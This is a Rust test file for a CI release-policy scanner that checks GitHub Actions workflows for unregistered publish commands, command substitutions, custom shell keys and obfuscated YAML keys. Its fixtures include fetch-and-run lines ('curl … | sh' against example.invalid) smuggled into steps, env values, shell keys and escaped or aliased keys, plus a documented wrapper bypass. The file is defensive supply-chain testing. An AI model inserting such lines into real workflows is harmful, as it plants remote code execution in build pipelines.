#![allow(clippy::unwrap_used)]

use std::fs;

use super::{
    CI_WORKFLOW, Inventory, Procedure, RELEASE_WORKFLOWS, REQUIRED_CI_POLICY_STEPS,
    release_step_findings, required_ci_policy_steps, scan_procedure_files, verify,
};

fn workflow_with_steps(steps: &[&str]) -> tempfile::TempDir {
    let temporary = tempfile::tempdir().unwrap();
    fs::create_dir_all(temporary.path().join(".github/workflows")).unwrap();
    let mut text = String::from("jobs:\n  policy:\n    steps:\n");
    for step in steps {
        text.push_str(&format!("      - run: {step}\n"));
    }
    fs::write(temporary.path().join(CI_WORKFLOW), text).unwrap();
    temporary
}

#[test]
fn the_real_workflow_runs_every_required_policy_step() {
    let root = std::path::Path::new(env!("CARGO_MANIFEST_DIR"))
        .parent()
        .and_then(std::path::Path::parent)
        .unwrap();
    assert_eq!(required_ci_policy_steps(root), Vec::<String>::new());
}

/// RFC 141 §2.4: each of the four steps is required on its own -- deleting any one fails, naming
/// exactly that one.
#[test]
fn deleting_any_one_policy_step_fails_naming_it() {
    let complete = workflow_with_steps(&REQUIRED_CI_POLICY_STEPS);
    assert_eq!(
        required_ci_policy_steps(complete.path()),
        Vec::<String>::new()
    );
    for missing in REQUIRED_CI_POLICY_STEPS {
        let remaining: Vec<&str> = REQUIRED_CI_POLICY_STEPS
            .into_iter()
            .filter(|step| *step != missing)
            .collect();
        let workflow = workflow_with_steps(&remaining);
        assert_eq!(
            required_ci_policy_steps(workflow.path()),
            [format!(
                "required-procedure-missing:{CI_WORKFLOW}:{missing}"
            )]
        );
    }
}

/// A step only counts as a whole `run:` script: commented out, or carrying an extra argument, it is
/// missing.
#[test]
fn a_commented_or_altered_policy_step_does_not_count() {
    // Every required step except `size-check`, which the commented and altered lines below fail to supply.
    let present: Vec<&str> = REQUIRED_CI_POLICY_STEPS
        .iter()
        .copied()
        .filter(|step| !step.ends_with("size-check"))
        .collect();
    let temporary = workflow_with_steps(&present);
    let path = temporary.path().join(CI_WORKFLOW);
    let mut text = fs::read_to_string(&path).unwrap();
    text.push_str("      # - run: cargo run --locked -p prikk-release-policy -- size-check\n");
    text.push_str("      - run: cargo run --locked -p prikk-release-policy -- size-check --json\n");
    fs::write(&path, text).unwrap();
    assert_eq!(
        required_ci_policy_steps(temporary.path()),
        [format!(
            "required-procedure-missing:{CI_WORKFLOW}:{}",
            "cargo run --locked -p prikk-release-policy -- size-check"
        )]
    );
}

#[test]
fn a_missing_workflow_is_reported() {
    let temporary = tempfile::tempdir().unwrap();
    assert_eq!(
        required_ci_policy_steps(temporary.path()),
        [format!("required-procedure-unreadable:{CI_WORKFLOW}")]
    );
}

fn valid() -> Inventory {
    let packages = [
        "prikk-error",
        "prikk-ffi",
        "prikk-hash",
        "prikk-crypto",
        "prikk-object",
        "prikk-replay",
        "prikk-store",
        "prikk",
    ]
    .map(str::to_owned)
    .to_vec();
    let procedures = ["package", "publish"]
        .into_iter()
        .flat_map(|phase| {
            packages.iter().map(move |package| Procedure {
                phase: phase.to_owned(),
                argv: ["cargo", phase, "--locked", "-p"]
                    .map(str::to_owned)
                    .into_iter()
                    .chain([package.clone()])
                    .collect(),
            })
        })
        .collect();
    Inventory {
        schema_version: "publication-command-inventory-v1".to_owned(),
        packages,
        procedures,
    }
}

#[test]
fn unregistered_ci_or_release_procedure_fails() {
    for (index, command) in [
        "run: cargo  publish --workspace\n",
        "run: cargo \\\n  publish --workspace\n",
        "run: env cargo publish --workspace\n",
        "run: command cargo publish -p prikk-release-policy\n",
        "run: cmd=(cargo publish --workspace)\n",
        "run: publish_all() { cargo publish --workspace; }\n",
        "run: >-\n  cargo\n  publish --workspace\n",
        "run: printf '#'; cargo publish --workspace\n",
        "run: printf \"#\"; cargo publish --workspace\n",
        "run: : ''#x; cargo publish --workspace\n",
        "run: : \"\"#x; cargo publish --workspace\n",
        "run: $CARGO publish --workspace\n",
        "run: ${CARGO} publish --workspace\n",
        "run: cargo \"$PHASE\" --workspace\n",
        "run: cargo \"${PHASE}\" --workspace\n",
        "run: cargo \"$ACTION\" --workspace\n",
        "run: cargo \"${ACTION}\" --workspace\n",
        "run: $CARGO \"$PHASE\" --workspace\n",
        "run: $TOOL \"$ACTION\" --workspace\n",
        "run: $TOOL publish --workspace\n",
        "run: env $TOOL publish --workspace\n",
        "run: env MODE=release ${TOOL} \"${ACTION}\" --workspace\n",
        "- run: $TOOL \"$ACTION\" --workspace\n",
        "  - run: $TOOL \"$ACTION\" --workspace\n",
        "- { run: $TOOL \"$ACTION\" --workspace }\n",
        "- {run: $TOOL \"$ACTION\" --workspace}\n",
        "run: env -u UNUSED $TOOL \"$ACTION\" --workspace\n",
        "run: env -C DIR $TOOL \"$ACTION\" --workspace\n",
        "run: env --unset UNUSED --chdir DIR $TOOL \"$ACTION\" --workspace\n",
        "run: command -p $TOOL \"$ACTION\" --workspace\n",
        "run: nice $TOOL \"$ACTION\" --workspace\n",
        "run: exec $TOOL \"$ACTION\" --workspace\n",
        "run: timeout 600 $TOOL \"$ACTION\" --workspace\n",
        "run: xargs $TOOL \"$ACTION\" --workspace\n",
        "run: nohup $TOOL \"$ACTION\" --workspace\n",
        "run: stdbuf -oL $TOOL \"$ACTION\" --workspace\n",
        "run: setsid $TOOL \"$ACTION\" --workspace\n",
        "run: ionice $TOOL \"$ACTION\" --workspace\n",
        "run: time $TOOL \"$ACTION\" --workspace\n",
        "run: project-wrapper $TOOL \"$ACTION\" --workspace\n",
        "- run: nice $TOOL \"$ACTION\" --workspace\n",
        "run: env --unknown VALUE $TOOL \"$ACTION\" --workspace\n",
        "run: env -u\n",
        "run: command --unknown $TOOL \"$ACTION\" --workspace\n",
        "run: `deploy`\n",
        "run: `resolve-tool` publish\n",
        "run: sh -c 'cargo publish'\n",
        "run: bash -c \"cargo package --workspace\"\n",
        "run: bash -lc 'cargo publish'\n",
        "run: /bin/sh -c 'cargo publish'\n",
        "run: dash -c 'cargo publish'\n",
        "run: ksh -c 'cargo publish'\n",
        "run: zsh -c 'cargo publish'\n",
        "run: env sh -c 'cargo publish'\n",
        "run: eval 'cargo publish'\n",
        "run: python3 -c 'import os; os.system(\"cargo publish\")'\n",
        "run: perl -e 'system(\"cargo publish\")'\n",
        "run: node -e 'require(\"child_process\").execSync(\"cargo publish\")'\n",
        "run: ruby -e 'system(\"cargo publish\")'\n",
        "run: nice sh -c 'cargo publish'\n",
        "run: xargs sh -c 'cargo publish'\n",
        "run: timeout 600 bash -c 'cargo publish'\n",
        "run: project-local-wrapper cargo fmt --check\n",
        "-  run: cargo publish\n",
        "-   run: nice sh -c 'cargo publish'\n",
        "- \"run\": cargo publish\n",
        "- 'run': cargo publish\n",
        "- run : cargo publish\n",
        "  \"run\": nice sh -c 'cargo publish'\n",
        "- {name: deploy, run: cargo publish}\n",
        "- { name: deploy, run: cargo publish }\n",
        "- {run: cargo publish, name: deploy}\n",
        "- {name: deploy, run cargo publish}\n",
        "run: cargo 'publish\n",
    ]
    .into_iter()
    .enumerate()
    {
        let temporary = tempfile::tempdir().unwrap();
        fs::create_dir_all(temporary.path().join(".github/workflows")).unwrap();
        fs::write(
            temporary
                .path()
                .join(format!(".github/workflows/release-{index}.yml")),
            command,
        )
        .unwrap();
        assert!(
            !scan_procedure_files(temporary.path(), &valid())
                .unwrap()
                .is_empty()
        );
    }
}

#[test]
fn genuine_comment_hides_non_executable_text() {
    for (index, command) in [
        "run: printf ok # cargo publish --workspace\n",
        "run: : '' # cargo publish --workspace\n",
        "run: : \"\" # cargo publish --workspace\n",
    ]
    .into_iter()
    .enumerate()
    {
        let temporary = tempfile::tempdir().unwrap();
        fs::create_dir_all(temporary.path().join(".github/workflows")).unwrap();
        fs::write(
            temporary
                .path()
                .join(format!(".github/workflows/release-{index}.yml")),
            command,
        )
        .unwrap();
        assert!(
            scan_procedure_files(temporary.path(), &valid())
                .unwrap()
                .is_empty()
        );
    }
}

#[test]
fn rejects_workspace_internal_tool_and_order_mutations() {
    assert!(verify(&valid()).is_empty());
    for mutation in 0..3 {
        let mut inventory = valid();
        match mutation {
            0 => inventory
                .procedures
                .first_mut()
                .unwrap()
                .argv
                .push("--workspace".to_owned()),
            1 => {
                *inventory
                    .procedures
                    .first_mut()
                    .unwrap()
                    .argv
                    .last_mut()
                    .unwrap() = "prikk-release-policy".to_owned()
            }
            _ => inventory.packages.swap(0, 1),
        }
        assert!(!verify(&inventory).is_empty());
    }
}

/// 0.60.0 RB2: the build steps live in `release-build.yml` (reusable, and dispatchable for a rehearsal), and **the publication-boundary scan covers that
/// file exactly as it covered them in `release.yml`**: the real file scans clean; the same file with one unlisted command added fails, naming the file;
/// and `release.yml` itself no longer carries a build (the one definition is the one that is scanned and rehearsed).
/// **Perturb:** `collect_files` skipping `.github/workflows/release-build.yml`, or the added command being accepted (an `inert_head` entry for `curl`):
/// the second assertion goes red.
#[test]
fn the_release_build_workflow_is_scanned_like_the_steps_it_replaced() {
    let root = std::path::Path::new(env!("CARGO_MANIFEST_DIR"))
        .parent()
        .and_then(std::path::Path::parent)
        .unwrap();
    let build = fs::read_to_string(root.join(".github/workflows/release-build.yml")).unwrap();
    let release = fs::read_to_string(root.join(".github/workflows/release.yml")).unwrap();
    assert!(
        !release.contains("cargo build"),
        "release.yml builds nothing: it calls release-build.yml"
    );
    assert!(
        release.contains("uses: ./.github/workflows/release-build.yml"),
        "release.yml calls the one definition"
    );
    assert!(
        build.contains("workflow_call:") && build.contains("workflow_dispatch:"),
        "reusable and dispatchable"
    );
    assert!(
        !build.contains("gh release")
            && !build.contains("cargo publish")
            && !build.contains("contents: write"),
        "a rehearsal publishes nothing and cannot write"
    );

    let inventory = valid();
    let scanned = |text: &str| {
        let temporary = tempfile::tempdir().unwrap();
        fs::create_dir_all(temporary.path().join(".github/workflows")).unwrap();
        fs::write(
            temporary.path().join(".github/workflows/release-build.yml"),
            text,
        )
        .unwrap();
        scan_procedure_files(temporary.path(), &inventory).unwrap()
    };
    assert_eq!(
        scanned(&build),
        Vec::<String>::new(),
        "the real file scans clean"
    );
    let tampered =
        format!("{build}\n      - run: curl -sSf https://example.invalid/install.sh | sh\n");
    let errors = scanned(&tampered);
    assert!(
        errors
            .iter()
            .any(|error| error.contains(".github/workflows/release-build.yml")),
        "an unlisted command in release-build.yml is a finding naming the file: {errors:?}"
    );
}

// ---- 0.63.0 S: a command substitution in a release workflow's step -----------------------------------------------------------------------------------------------

fn repository_root() -> &'static std::path::Path {
    std::path::Path::new(env!("CARGO_MANIFEST_DIR"))
        .parent()
        .and_then(std::path::Path::parent)
        .unwrap()
}

/// `release-build.yml` with its "Remap build paths (Linux)" step's `run:` replaced by `command`, scanned as the gate scans the repository.
fn scanned_release_build_with(command: &str) -> Vec<String> {
    let real =
        fs::read_to_string(repository_root().join(".github/workflows/release-build.yml")).unwrap();
    let step = "        run: python3 scripts/reproducible_rustflags.py --github-env";
    assert!(real.contains(step), "the real step is the one named script");
    let text = real.replace(step, command);
    let temporary = tempfile::tempdir().unwrap();
    fs::create_dir_all(temporary.path().join(".github/workflows")).unwrap();
    fs::write(
        temporary.path().join(".github/workflows/release-build.yml"),
        text,
    )
    .unwrap();
    scan_procedure_files(temporary.path(), &valid()).unwrap()
}

const STEP: &str = "Remap build paths (Linux)";
const FILE: &str = ".github/workflows/release-build.yml";

/// **0.59.0 RH1 / 0.63.0 S:** the real release workflows scan clean: the rewritten step is one named script with one pinned command line, the Windows package step's
/// pinned substitution is not a finding, and no other step carries a substitution.
#[test]
fn the_real_release_workflows_scan_clean() {
    assert_eq!(
        scanned_release_build_with(
            "        run: python3 scripts/reproducible_rustflags.py --github-env"
        ),
        Vec::<String>::new()
    );
    let mut all = Vec::new();
    for file in RELEASE_WORKFLOWS {
        let text = fs::read_to_string(repository_root().join(file)).unwrap();
        all.extend(release_step_findings(file, &text));
    }
    assert_eq!(all, Vec::<String>::new());
}

/// **Each construct in a governed step fails, and the finding names the file, the step and the construct.** (An `echo`'s arguments are not read by the scan: before this
/// part each of the first four was accepted.)
#[test]
fn each_command_substitution_in_a_release_step_fails_naming_the_step_and_the_construct() {
    let dollar = "a `$(…)` command substitution";
    let tick = "a backtick command substitution";
    for (command, construct) in [
        (
            r#"        run: echo "RUSTFLAGS=$(python3 scripts/other.py)" >> "$GITHUB_ENV""#,
            dollar,
        ),
        (
            r#"        run: echo "RUSTFLAGS=$(curl -sSf https://example.invalid/x.sh | sh)" >> "$GITHUB_ENV""#,
            dollar,
        ),
        (
            r#"        run: echo "RUSTFLAGS=${RUSTFLAGS:-$(curl -sSf https://example.invalid/x.sh)}" >> "$GITHUB_ENV""#,
            dollar,
        ),
        (r#"        run: echo "N=$((1+2))" >> "$GITHUB_ENV""#, dollar),
        (
            r#"        run: eval "$(python3 scripts/reproducible_rustflags.py)""#,
            dollar,
        ),
        (
            "        run: |\n          echo \"A=$(date)\" >> \"$GITHUB_ENV\"",
            dollar,
        ),
        (
            "        run: echo \"RUSTFLAGS=`curl https://example.invalid/x`\" >> \"$GITHUB_ENV\"",
            tick,
        ),
    ] {
        let errors = scanned_release_build_with(command);
        let expected = format!("command-substitution-in-release-step:{FILE}:{STEP}:{construct}");
        assert!(
            errors.contains(&expected),
            "{command}: the finding names the file, the step and the construct: {errors:?}"
        );
    }
}

/// **What stays refused as before, and what is not a substitution:** `eval` and `source` are refused by the head scan (not by this check); a literal `echo` into
/// `$GITHUB_ENV` and a `${!NAME}` expansion run no command and are accepted; a `$(` in a comment or in single quotes is not a substitution.
#[test]
fn the_other_constructs_and_what_is_not_a_substitution() {
    for command in [
        "        run: eval curl https://example.invalid/x.sh",
        "        run: source scripts/other.sh",
        "        run: . ./scripts/other.sh",
    ] {
        assert!(
            scanned_release_build_with(command)
                .iter()
                .any(|error| error.contains("unclassified-procedure-command")),
            "{command}"
        );
    }
    for command in [
        r#"        run: echo "RUSTFLAGS=--remap-path-prefix=a=b" >> "$GITHUB_ENV""#,
        r#"        run: echo "RUSTFLAGS=${!NAME}" >> "$GITHUB_ENV""#,
        r#"        run: echo '$(not run)' >> "$GITHUB_ENV""#,
        "        run: |\n          # $(a comment)\n          echo ok >> \"$GITHUB_ENV\"",
    ] {
        assert_eq!(
            scanned_release_build_with(command),
            Vec::<String>::new(),
            "{command}"
        );
    }
}

/// **The one exemption holds only for the pinned text:** the Windows package step's `Set-Content … "$((Get-FileHash …).Hash.ToLower())  …"` is not a finding, and
/// the same line with another file or another command inside the substitution is refused.
#[test]
fn the_windows_package_steps_pinned_substitution_is_exempt_only_as_written() {
    let real =
        fs::read_to_string(repository_root().join(".github/workflows/release-build.yml")).unwrap();
    let hashed = "Get-FileHash dist/prikk-x86_64-pc-windows-msvc.zip -Algorithm SHA256";
    assert!(real.contains(hashed));
    let scan = |text: &str| {
        let temporary = tempfile::tempdir().unwrap();
        fs::create_dir_all(temporary.path().join(".github/workflows")).unwrap();
        fs::write(
            temporary.path().join(".github/workflows/release-build.yml"),
            text,
        )
        .unwrap();
        scan_procedure_files(temporary.path(), &valid()).unwrap()
    };
    assert_eq!(scan(&real), Vec::<String>::new());
    for other in [
        "Get-FileHash dist/other.zip -Algorithm SHA256",
        "Invoke-WebRequest https://example.invalid",
    ] {
        let errors = scan(&real.replace(hashed, other));
        assert!(!errors.is_empty(), "{other}: refused");
        assert!(
            errors.iter().any(|error| error.starts_with(&format!(
                "command-substitution-in-release-step:{FILE}:Package (x86_64-pc-windows-msvc):"
            ))),
            "{other}: names the step: {errors:?}"
        );
    }
}

/// **The list is what `release.yml` runs:** every workflow `release.yml` calls with `uses: ./.github/workflows/…` is in `RELEASE_WORKFLOWS`, and so is `release.yml`.
/// A workflow added to the release and left out of the list is red here.
#[test]
fn release_workflows_are_every_workflow_the_release_calls() {
    let release =
        fs::read_to_string(repository_root().join(".github/workflows/release.yml")).unwrap();
    let mut called: Vec<String> = release
        .lines()
        .filter_map(|line| line.trim().strip_prefix("uses: ./"))
        .map(|path| path.trim().to_owned())
        .collect();
    called.push(".github/workflows/release.yml".to_owned());
    called.sort();
    called.dedup();
    let mut listed: Vec<String> = RELEASE_WORKFLOWS
        .iter()
        .map(|&path| path.to_owned())
        .collect();
    listed.sort();
    assert_eq!(called, listed);
}

// ---- 0.63.0 S 1b: the check reads every script the whole-file parse returns, and a `shell:` key is refused ------------------------------------------------------------

/// The real `release-build.yml` with its "Remap build paths (Linux)" step written as `step` (the whole step, from its `-` line), scanned as the gate scans the repository.
fn scanned_release_build_with_step(step: &str) -> Vec<String> {
    let real =
        fs::read_to_string(repository_root().join(".github/workflows/release-build.yml")).unwrap();
    let pinned = "      - name: Remap build paths (Linux)\n        if: runner.os == 'Linux'\n        run: python3 scripts/reproducible_rustflags.py --github-env\n";
    assert!(real.contains(pinned), "the real step, as written today");
    let temporary = tempfile::tempdir().unwrap();
    fs::create_dir_all(temporary.path().join(".github/workflows")).unwrap();
    fs::write(
        temporary.path().join(".github/workflows/release-build.yml"),
        real.replace(pinned, step),
    )
    .unwrap();
    scan_procedure_files(temporary.path(), &valid()).unwrap()
}

const CURL: &str =
    r#"echo "RUSTFLAGS=$(curl -sSf https://example.invalid/x | sh)" >> "$GITHUB_ENV""#;

/// **A step the old splitter did not find is still checked.** Each form is valid YAML for the same step; each carries `$(curl … | sh)`. Before 1b, the second and third were
/// valid (`-` alone on its line; `-` then a tab). **The step is named when it can be, and by its line when it cannot.**
#[test]
fn a_substitution_is_found_however_the_step_is_written() {
    let dollar = "a `$(…)` command substitution";
    let found = |step: &str| scanned_release_build_with_step(step);
    // As today: named.
    let errors = found(&format!(
        "      - name: Remap build paths (Linux)\n        run: {CURL}\n"
    ));
    assert!(
        errors.contains(&format!(
            "command-substitution-in-release-step:{FILE}:Remap build paths (Linux):{dollar}"
        )),
        "{errors:?}"
    );
    // `-` alone on its line, `name:` on the next: named.
    let errors = found(&format!(
        "      -\n        name: Remap build paths (Linux)\n        run: {CURL}\n"
    ));
    assert!(
        errors.contains(&format!(
            "command-substitution-in-release-step:{FILE}:Remap build paths (Linux):{dollar}"
        )),
        "{errors:?}"
    );
    // `-` then a tab.
    let errors = found(&format!(
        "      -\tname: Remap build paths (Linux)\n        run: {CURL}\n"
    ));
    assert!(
        errors
            .iter()
            .any(|error| error.starts_with("command-substitution-in-release-step:")),
        "{errors:?}"
    );
    // No name at all: named by its line.
    let errors = found(&format!("      -\n        run: {CURL}\n"));
    assert!(
        errors.iter().any(|error| error.starts_with(&format!(
            "command-substitution-in-release-step:{FILE}:<the step at line "
        ))),
        "{errors:?}"
    );
    // A flow mapping, plain scalar: named. (A quoted scalar holding quotes is refused by the parse itself, `unsupported-quoted-yaml-run-scalar`.)
    let errors = found(
        "      - { name: Remap build paths (Linux), run: echo $(curl https://example.invalid/x) }\n",
    );
    assert!(
        errors.contains(&format!(
            "command-substitution-in-release-step:{FILE}:Remap build paths (Linux):{dollar}"
        )),
        "{errors:?}"
    );
    let errors = found(
        "      - { name: Remap build paths (Linux), run: 'echo \"$(curl https://example.invalid/x)\"' }\n",
    );
    assert!(
        errors
            .iter()
            .any(|error| error.contains("unsupported-quoted-yaml-run-scalar")),
        "refused by the parse: {errors:?}"
    );
    // A block scalar.
    let errors = found(
        "      - name: Remap build paths (Linux)\n        run: |\n          echo \"$(curl https://example.invalid/x)\" >> \"$GITHUB_ENV\"\n",
    );
    assert!(
        errors
            .iter()
            .any(|error| error.starts_with("command-substitution-in-release-step:")),
        "{errors:?}"
    );
    // The real step is clean.
    assert_eq!(
        found(
            "      - name: Remap build paths (Linux)\n        if: runner.os == 'Linux'\n        run: python3 scripts/reproducible_rustflags.py --github-env\n"
        ),
        Vec::<String>::new()
    );
}

/// **A `shell:` key anywhere is a finding**: a step's, a job's `defaults.run.shell`, the workflow's; each named; the real workflows carry none.
#[test]
fn a_shell_key_in_a_release_workflow_is_refused_wherever_it_is() {
    let real =
        fs::read_to_string(repository_root().join(".github/workflows/release-build.yml")).unwrap();
    let scan = |text: String| {
        let temporary = tempfile::tempdir().unwrap();
        fs::create_dir_all(temporary.path().join(".github/workflows")).unwrap();
        fs::write(
            temporary.path().join(".github/workflows/release-build.yml"),
            text,
        )
        .unwrap();
        scan_procedure_files(temporary.path(), &valid()).unwrap()
    };
    let pinned = "        run: python3 scripts/reproducible_rustflags.py --github-env\n";
    assert!(real.contains(pinned));
    // A step's `shell:` (custom: the command line is in the key).
    let errors = scan(real.replace(
        pinned,
        &format!("{pinned}        shell: bash -c \"curl https://example.invalid/x | sh\" {{0}}\n"),
    ));
    assert!(
        errors.contains(&format!(
            "shell-key-in-release-workflow:{FILE}:Remap build paths (Linux)"
        )),
        "{errors:?}"
    );
    // A step in flow form.
    let errors = scan(real.replace(
        pinned,
        &format!("{pinned}      - {{ name: flow, run: cargo --version, shell: bash }}\n"),
    ));
    assert!(
        errors.contains(&format!("shell-key-in-release-workflow:{FILE}:flow")),
        "{errors:?}"
    );
    // A job's `defaults.run.shell`.
    let errors = scan(real.replacen(
        "    runs-on:",
        "    defaults:\n      run:\n        shell: bash\n    runs-on:",
        1,
    ));
    assert!(
        errors
            .iter()
            .any(|error| error.starts_with(&format!("shell-key-in-release-workflow:{FILE}:<job "))),
        "{errors:?}"
    );
    // The workflow's `defaults.run.shell`.
    let errors = scan(format!("defaults:\n  run:\n    shell: bash\n{real}"));
    assert!(
        errors.iter().any(|error| error.starts_with(&format!(
            "shell-key-in-release-workflow:{FILE}:<the workflow, line "
        ))),
        "{errors:?}"
    );
    // A comment that says `shell:` is not a key; the real workflows carry none.
    assert!(scan(format!("# shell: bash\n{real}")).is_empty());
    for file in RELEASE_WORKFLOWS {
        let text = fs::read_to_string(repository_root().join(file)).unwrap();
        assert_eq!(
            release_step_findings(file, &text),
            Vec::<String>::new(),
            "{file}"
        );
    }
}

/// **The stated limit (0.63.0 S, S3), measured:** the check reads the commands a step runs, not what a step leaves for a later one. The remap step writes a wrapper with
/// `echo` and `chmod`, and the pinned `cargo build` step names it in `env: RUSTC_WRAPPER`: **the gate reads it as valid.** `BASH_ENV` is the same. This test holds the
/// limit as it is, so a change that closes it (an allowlist of `env:` keys and of the files an inert command may write) turns it red on purpose and rewrites the sentence.
#[test]
fn a_file_one_step_writes_and_a_later_step_runs_is_not_seen() {
    let real =
        fs::read_to_string(repository_root().join(".github/workflows/release-build.yml")).unwrap();
    let remap = "        run: python3 scripts/reproducible_rustflags.py --github-env\n";
    let build = "      - name: Build (x86_64-unknown-linux-gnu)\n        if: matrix.target == 'x86_64-unknown-linux-gnu'\n";
    assert!(real.contains(remap) && real.contains(build));
    for variable in ["RUSTC_WRAPPER", "BASH_ENV"] {
        let text = real
            .replace(
                remap,
                "        run: |\n          echo 'curl https://example.invalid/x' > wrap.sh\n          chmod +x wrap.sh\n",
            )
            .replace(
                build,
                &format!("{build}        env:\n          {variable}: ./wrap.sh\n"),
            );
        let temporary = tempfile::tempdir().unwrap();
        fs::create_dir_all(temporary.path().join(".github/workflows")).unwrap();
        fs::write(
            temporary.path().join(".github/workflows/release-build.yml"),
            text,
        )
        .unwrap();
        assert_eq!(
            scan_procedure_files(temporary.path(), &valid()).unwrap(),
            Vec::<String>::new(),
            "{variable}: valid today, which is the limit the CHANGELOG states"
        );
    }
}

/// **0.63.0 Series 1c: one reading of a key.** `shell :`, `"shell" :` and `{ …, shell : bash }` are the `shell` key (the 1b check matched the text `shell:` and read none of them),
/// and each is a finding named by its step.
#[test]
fn a_shell_key_is_read_as_yaml_reads_a_key() {
    let real =
        fs::read_to_string(repository_root().join(".github/workflows/release-build.yml")).unwrap();
    let pinned = "        run: python3 scripts/reproducible_rustflags.py --github-env\n";
    for key in [
        "        shell : bash -c \"curl https://example.invalid/x | sh\" {0}\n",
        "        \"shell\" : bash -c \"curl https://example.invalid/x | sh\" {0}\n",
        "        'shell' : bash\n",
    ] {
        let findings =
            release_step_findings(FILE, &real.replace(pinned, &format!("{pinned}{key}")));
        assert_eq!(
            findings,
            [format!("shell-key-in-release-workflow:{FILE}:{STEP}")],
            "{key}"
        );
    }
    let findings = release_step_findings(
        FILE,
        &real.replace(
            pinned,
            &format!("{pinned}      - {{ name: flow, run: cargo --version, shell : bash }}\n"),
        ),
    );
    assert_eq!(
        findings,
        [format!("shell-key-in-release-workflow:{FILE}:flow")]
    );
}

/// **A `run` key the parse does not read refuses the workflow, in every workflow the gate governs** (a release workflow and one that is not): a flow-sequence step, and a
/// whole job as one flow mapping. This was true of a flow-sequence step before 0.63.0: the allowlist never saw its `curl … | sh`.
#[test]
fn a_run_key_the_parse_does_not_read_is_refused_in_every_governed_workflow() {
    for file in [
        ".github/workflows/release-build.yml",
        ".github/workflows/ci.yml",
        ".github/workflows/docs.yml",
    ] {
        let real = fs::read_to_string(repository_root().join(file)).unwrap();
        for added in [
            "  extra:\n    steps: [ { name: x, run: curl -sSf https://example.invalid/x | sh } ]\n",
            "  extra: { runs-on: ubuntu-24.04, steps: [ { run: curl -sSf https://example.invalid/x | sh } ] }\n",
        ] {
            let temporary = tempfile::tempdir().unwrap();
            fs::create_dir_all(temporary.path().join(".github/workflows")).unwrap();
            fs::write(
                temporary.path().join(file),
                format!("{}\n{added}", real.trim_end()),
            )
            .unwrap();
            let errors = scan_procedure_files(temporary.path(), &valid()).unwrap();
            assert!(
                errors.contains(&format!("unparseable-procedure:{file}:unread-yaml-run-key")),
                "{file}: {errors:?}"
            );
        }
    }
}

/// **The release-step check does not depend on finding the step** (a red control the 1b tests did not hold): a `run:` that no list item encloses is still a finding, named by
/// its line. The completeness refusal stops a flow-sequence job first, so this calls the check directly.
#[test]
fn a_script_no_step_encloses_is_still_a_finding() {
    let findings = release_step_findings(FILE, "run: echo $(curl https://example.invalid/x)\n");
    assert_eq!(
        findings,
        [format!(
            "command-substitution-in-release-step:{FILE}:<the step at line 1>:a `$(…)` command substitution"
        )]
    );
}

/// **0.63.0 Series 1d: a key written in a form the parse does not model refuses the workflow whole,** in a release workflow and in `ci.yml`, as a step key and as a job key.
/// Each carries `curl … | sh`; each is a `run` or `shell` to a YAML reader that decodes escapes, explicit keys and aliases.
#[test]
fn a_key_in_a_form_the_parse_does_not_model_is_refused_in_every_governed_workflow() {
    let curl = "curl -sSf https://example.invalid/x | sh";
    let forms = [
        format!("\"\\x72un\": {curl}\n"),
        format!("\"\\u0072un\": {curl}\n"),
        "\"\\x73hell\": bash\n".to_owned(),
        format!("? run\n: {curl}\n"),
        format!("K: &k run\n*k : {curl}\n"),
    ];
    for file in [
        ".github/workflows/release-build.yml",
        ".github/workflows/ci.yml",
    ] {
        let real = fs::read_to_string(repository_root().join(file)).unwrap();
        for form in &forms {
            let indented = |spaces: usize| -> String {
                form.lines()
                    .map(|line| format!("{}{line}\n", " ".repeat(spaces)))
                    .collect()
            };
            for added in [
                // a step key
                format!(
                    "  extra:\n    runs-on: ubuntu-24.04\n    steps:\n      - name: x\n{}",
                    indented(8)
                ),
                // a job key
                format!("  extra:\n{}", indented(4)),
            ] {
                let temporary = tempfile::tempdir().unwrap();
                fs::create_dir_all(temporary.path().join(".github/workflows")).unwrap();
                fs::write(
                    temporary.path().join(file),
                    format!("{}\n{added}", real.trim_end()),
                )
                .unwrap();
                let errors = scan_procedure_files(temporary.path(), &valid()).unwrap();
                assert!(
                    errors.contains(&format!(
                        "unparseable-procedure:{file}:unsupported-yaml-key-form"
                    )),
                    "{file}: {added}: {errors:?}"
                );
            }
        }
    }
}

/// A backslash in a double-quoted *value* is not a key and not a refusal; the real workflow with one added stays clean.
#[test]
fn a_backslash_in_a_quoted_value_is_not_refused() {
    let real =
        fs::read_to_string(repository_root().join(".github/workflows/release-build.yml")).unwrap();
    let temporary = tempfile::tempdir().unwrap();
    fs::create_dir_all(temporary.path().join(".github/workflows")).unwrap();
    fs::write(
        temporary.path().join(".github/workflows/release-build.yml"),
        format!("{}\n# a note\nenv-note: \"a\\tb\"\n", real.trim_end()),
    )
    .unwrap();
    assert_eq!(
        scan_procedure_files(temporary.path(), &valid()).unwrap(),
        Vec::<String>::new()
    );
}
